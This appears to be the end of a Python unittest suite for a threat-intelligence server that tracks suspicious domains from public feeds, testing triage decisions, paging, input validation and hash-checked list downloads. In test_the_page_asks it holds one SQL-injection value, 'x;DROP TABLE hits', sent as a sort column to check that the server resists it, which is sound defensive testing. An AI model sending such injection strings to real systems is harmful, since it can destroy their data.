        self.assertEqual(([_["trail"] for _ in self.rows("fine")], [_["trail"] for _ in self.rows("false")]), (["nobody.example"], ["false.example"]))
        self.assertEqual(self.store._answer("evil.example", "static")["answer"], "open")
        self.assertNotIn("Vidar", self.ask(self.public + "/v1/false-alarms")[1])
        self.assertEqual(self.page("/api/decide", {"trail": ["evil.example"], "kind": "real"})[0], 200)       # one click, and the reason is still there
        self.assertEqual(self.page("/api/decide", {"trail": ["new.cc"], "kind": "skip"})[0], 200)             # another answer does not take the old reason
        self.store.refresh()
        self.assertEqual((waiting(), [_["reason"] for _ in self.rows("real")], [_["reason"] for _ in self.rows("skip")]), ([], ["Vidar, on ThreatFox"], [""]))

    def test_every_feed_has_its_kind(self):
        for path in glob.glob(os.path.join(ROOT, "feeds", "*.py")):
            with open(path, encoding="utf8") as f:
                feed = dict(re.findall(r'(?m)^__(info|reference)__ = "([^"]+)"', f.read()))
            if "info" in feed and feed["reference"] != "emergingthreats.net":       # three lists of different kinds under one name
                self.assertEqual(server.meaning(None, feed["reference"])[1], server.meaning([feed["info"]], None)[1], path)

    def test_the_page_asks(self):
        self.trusted(1, *([self.entry()] + [self.entry("a%d_x.example" % _, list="openphish.com", events=_, inbound=_ % 2 == 1) for _ in range(1, 121)]))
        for view in ["inside", "skip"] + list(server.Store.LOOKS) + list(server.Store.NETWORKS) + list(server.Store.PARTS) + list(server.Store.FINDS) + ["add", "fine", "false", "real", "journal"]:
            for column in list(server.Store.PART_SORTS) + ["-what", "-networks", "trails", "-first", "days", "x;DROP TABLE hits"]:
                self.rows(view, "&sort=" + urllib.parse.quote(column))
        self.assertEqual([len(self.rows("every", "&page=%d" % _)) for _ in (0, 1, 2, 3, 10 ** 9)], [50, 50, 21, 21, 21])
        self.assertEqual([_["asked"] + _["came"] for _ in self.rows("every", "&sort=-events")][:2], [120, 119])
        self.assertEqual([_["trail"] for _ in self.rows("every", "&q=A12_")], ["a12_x.example"])           # _ and % are not wildcards
        self.store.published.load(["evil.example,vidar (malware),(static)"])
        self.store.refresh()
        self.assertEqual([_["trail"] for _ in self.rows("every", "&q=Vidar")], ["evil.example"])
        for path in ("/api/rows?view=nothing", "/api/rows?view=every&page=x", "/api/trail?id=x", "/api/trail"):
            self.assertEqual(self.page(path)[0], 400, path)
        self.assertEqual(self.page("/api/trail?id=99999")[0], 404)
        code, answer = self.page("/api/trail?id=%d" % self.rows("every", "&q=evil")[0]["id"])
        self.assertEqual((code, answer["trail"], len(answer["days"]), answer["summary"]["inside"], answer["listed"]), (200, "evil.example", 1, 1, True))
        self.assertEqual([len(self.rows("reporters", "&id=%d" % answer["id"])), len(self.rows("sent", "&id=1&size=100")), len(self.rows("sent", "&id=1&size=25&page=4")), len(self.rows("sent-outside", "&id=1&size=100"))], [1, 100, 21, 60])
        self.assertEqual(sum(self.page("/api/sparks?ids=%d" % answer["id"])[1][str(answer["id"])]), 1)
        self.assertEqual([self.page(_)[0] for _ in ("/api/rows?view=every&size=5000", "/api/sparks?ids=x", "/api/rows?view=sent&id=x")], [400] * 3)
        self.assertEqual(self.page("/api/decide", {"trail": ["a1_x.example", "a3_x.example"], "kind": "real"})[0], 200)      # many at once
        self.assertEqual(len(self.rows("real")), 2)
        self.assertNotIn("place", json.dumps(answer))
        for bad in ({}, [], {"trail": [], "kind": "real"}, {"trail": ["x"] * 101, "kind": "real"}, {"trail": 5, "kind": "false"}, {"trail": "x", "kind": "delete"}, {"trail": "x", "kind": "false", "reason": "x" * 201}, {"trail": "x", "kind": "false", "reason": "a\nb"}, {"trail": "x", "kind": "false", "reason": " "}):
            self.assertEqual(self.page("/api/decide", bad)[0], 400, bad)
        self.assertEqual(self.page("/api/overview")[1]["trails"], 121)

    def test_old_reports_become_totals(self):
        self.trusted(1)
        self.post(self.network(2, self.entry("other.example")), address="5.5.2.1")
        with self.store.lock, self.store.db:
            self.store.db.execute("UPDATE hits SET day = '2020-01-01' WHERE network = 1")
            self.store.db.execute("UPDATE networks SET last = ?, days = 1 WHERE id = 2", (server._day(20),))      # came once
        self.store.trim()
        self.assertEqual(self.store.db.execute("SELECT day, networks, events FROM totals").fetchall(), [("2020-01-01", 1, 5)])
        self.assertEqual([self.store.db.execute("SELECT COUNT(*) FROM %s" % _).fetchone()[0] for _ in ("hits", "networks", "trails")], [0, 1, 1])  # nosec B608

    def test_the_list_of_trails_is_fetched(self):
        with open(os.path.join(ROOT, "data", "mass_scanner.txt"), "rb") as f:
            scanners = f.read()
        content = "".join("t%d.example,x,(static)\n" % _ for _ in range(1000001)).encode("ascii")
        replies = {"x/l.sha256": server.hashlib.sha256(content).hexdigest().encode("ascii") + b"  l\n", "x/l.gz": gzip.compress(content, 1), server.SCANNERS_URL: scanners}
        self.addCleanup(setattr, server.urllib.request, "urlopen", server.urllib.request.urlopen)
        server.urllib.request.urlopen = lambda address, timeout: io.BytesIO(replies[address])
        published = server.Published(os.path.join(self.dir, "p.bin"))
        self.assertTrue(published.update("x/l"))
        self.assertFalse(published.update("x/l"))                   # nothing new
        scanner = [_ for _ in scanners.decode("utf8").splitlines() if re.match(r"\d", _)][0].split()[0]
        for one in (published, server.Published(published.path)):   # and after a restart
            self.assertTrue("t5.example" in one and scanner in one)
            self.assertEqual((one.why("t5.example"), one.why(scanner), one.why("google.example")), (["x", "(static)"], ["mass scanner", "(static)"], None))
            self.assertFalse("google.example" in one)
        for name, bad in (("x/l.gz", gzip.compress(content[:-30], 1)), ("x/l.sha256", b"0" * 64)):
            good, replies[name] = replies[name], bad
            self.assertRaises((ValueError, EOFError), server.Published(os.devnull).update, "x/l")
            replies[name] = good

    def test_where_a_trail_is_from(self):
        path = os.path.join(self.dir, "made")
        server.sys.modules["provenance"].build([("evil.example", 1)], [("malware/other.txt", ""), ("malware/bad.txt", "https://report.example/1")], path, {"x": ["also-bad"]})
        with open(path, "rb") as f:
            content = f.read()
        replies = {"x/p.sha256": server.hashlib.sha256(content).hexdigest().encode("ascii"), "x/p.gz": gzip.compress(content)}
        self.addCleanup(setattr, server.urllib.request, "urlopen", server.urllib.request.urlopen)
        original, server.urllib.request.urlopen = server.urllib.request.urlopen, lambda address, timeout: io.BytesIO(replies[address])
        published = self.store.published
        self.assertEqual(published.source("evil.example"), {"file": "", "report": "", "names": ""})
        self.assertTrue(published.update_sources("x/p"))
        self.assertFalse(published.update_sources("x/p"))
        expected = {"file": "malware/bad.txt", "report": "https://report.example/1", "names": "also-bad"}
        self.assertEqual([_.source("evil.example") for _ in (published,)], [expected])
        self.assertEqual(published.source("google.example")["file"], "")
        self.assertIsNotNone(server.Published(published.path).sources)                  # and after a restart
        replies["x/p.sha256"] = b"0" * 64
        self.assertRaises(ValueError, published.update_sources, "x/p")
        self.assertEqual(published.source("evil.example"), expected)                    # the last good one stays
        server.urllib.request.urlopen = original
        self.trusted(1)
        self.assertEqual(self.page("/api/trail?id=1")[1]["source"], expected)

    def test_the_list_of_trails(self):
        with open(os.path.join(self.dir, "l.csv"), "w") as f:
            f.write("".join('t%d.example,x,(static)\n' % _ for _ in range(1000)))
        published = server.Published(os.path.join(self.dir, "p.bin"))
        with open(os.path.join(self.dir, "l.csv")) as f:
            self.assertEqual(published.load(f), 1000)
        self.assertTrue("t0.example" in published and "t999.example" in published)
        self.assertFalse("t1000.example" in published)


if __name__ == "__main__":
    unittest.main()
